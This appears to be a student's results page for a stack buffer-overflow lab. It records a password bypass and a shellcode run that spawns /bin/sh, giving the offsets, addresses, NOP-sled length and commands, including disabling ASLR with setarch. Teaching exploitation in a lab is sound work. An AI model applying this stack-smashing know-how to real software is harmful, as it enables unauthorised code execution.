# Results

Both required demonstrations completed successfully on a department Linux machine. This page records the commands and outcomes from my terminal tests.

## Summary

| Demonstration | Generated file | Result |
| --- | --- | --- |
| Password bypass | `attack_string` | Printed `You have entered the correct passwd` without entering the correct password. |
| Supplied shellcode execution | `shell_string` | Opened `/bin//sh`; `exit` returned to the original shell. |

## Tested environment and values

| Item | Recorded value |
| --- | --- |
| Target format | ELF 32-bit, little-endian, Intel 80386. |
| Debug information | Present; executable not stripped. |
| Generator | Python 3. |
| Padding before the saved return address | 20 bytes in the tested implementation. |
| Success-function address | `0x08049196`, confirmed with `nm`. |
| NOP sled length | 256 bytes in the tested implementation. |
| Working guessed stack address | `0xffffd9b0`. |
| ASLR setting for the shellcode test | Disabled for the target process using `setarch -R`. |

## Demonstration 1: password bypass

I checked the executable format with `file vuln_program`, then looked up the success function and generated the first payload:

```bash
nm vuln_program | grep target
python3 attack.py 08049196
./vuln_program < attack_string
```

The symbol lookup reported:

```text
08049196 T target
```

The program printed:

```text
You have entered the correct passwd
```

The program then returned to the original shell prompt. This matched the required outcome for the first demonstration.

![Terminal output from the password-bypass demonstration](../assets/password-bypass.png)

## Demonstration 2: supplied shellcode execution

I generated the second payload using the working stack address and ran the target with ASLR disabled for that process:

```bash
python3 attack.py shellcode ffffd9b0
setarch "$(uname -m)" -R ./vuln_program < shell_string
```

After the new shell opened, I entered:

```sh
echo "Shell: $0"
ps -p $$ -o pid,ppid,comm
exit
```

The `echo` command reported `Shell: /bin//sh`, and the process check listed the shell's command name as `sh`. After `exit`, the original shell prompt returned.

These observations matched the required outcome for the second demonstration.

![Terminal output from the supplied shellcode demonstration](../assets/shellcode-demo.png)

## Reproducibility and limitations

The addresses and 20-byte offset describe this build and testing environment. Different builds, environment variables, invocation paths, or debugger contexts can change the layout.

Disabling PIE does not disable stack ASLR. The shellcode test used `setarch -R` to disable ASLR for that process.

The results above document the terminal runs I completed. A patched target and comparisons between enabled protections remain future work.

Return to the [main README](../README.md) or read the [technical walkthrough](walkthrough.md).
